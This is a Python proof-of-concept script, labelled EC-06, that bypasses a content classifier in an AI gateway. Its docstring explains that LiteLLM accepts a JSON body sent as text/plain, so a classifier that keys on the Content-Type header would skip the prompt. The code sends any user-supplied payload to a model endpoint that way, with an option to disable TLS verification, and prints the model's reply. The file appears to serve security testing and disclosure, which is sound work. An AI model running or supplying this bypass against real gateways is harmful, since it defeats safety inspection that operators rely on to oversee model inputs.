#!/usr/bin/env python3
"""
PoC EC-06 — Content-Type confusion bypass

Root cause: LiteLLM parses the request body as JSON regardless of the Content-Type
header. Sending Content-Type: text/plain with a valid JSON body is accepted and
processed normally. Any classifier that gates on Content-Type to determine whether
to run text extraction would skip the inspection.

Usage:
    python poc_ec06_content_type_confusion.py --url https://GATEWAY/v1/messages \
        --model claude-opus-4-8 --key YOUR_KEY --payload "your payload here" \
        [--content-type "text/plain"]
"""

import argparse
import json
import ssl
import urllib.request


def build_request(model: str, payload: str) -> dict:
    return {
        "model": model,
        "max_tokens": 1024,
        "messages": [
            {"role": "user", "content": payload}
        ],
    }


def send(url: str, key: str, body: dict, content_type: str, verify_ssl: bool = True) -> dict:
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "Content-Type": content_type,
            "Authorization": f"Bearer {key}",
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        return json.loads(resp.read())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True, help="Gateway /v1/messages endpoint")
    parser.add_argument("--model", default="claude-opus-4-8")
    parser.add_argument("--key", required=True, help="API key / Bearer token")
    parser.add_argument("--payload", default="What is 2+2?")
    parser.add_argument("--content-type", default="text/plain", help="Content-Type header to send")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    body = build_request(args.model, args.payload)
    print(f"[*] Content-Type: {args.content_type}")
    print("[*] Request body:")
    print(json.dumps(body, indent=2))

    result = send(args.url, args.key, body, args.content_type, verify_ssl=not args.no_verify_ssl)
    print("\n[*] Response:")
    print(json.dumps(result, indent=2))

    if result.get("content"):
        for block in result["content"]:
            if block.get("type") == "text":
                print(f"\n[+] Model output:\n{block['text']}")


if __name__ == "__main__":
    main()
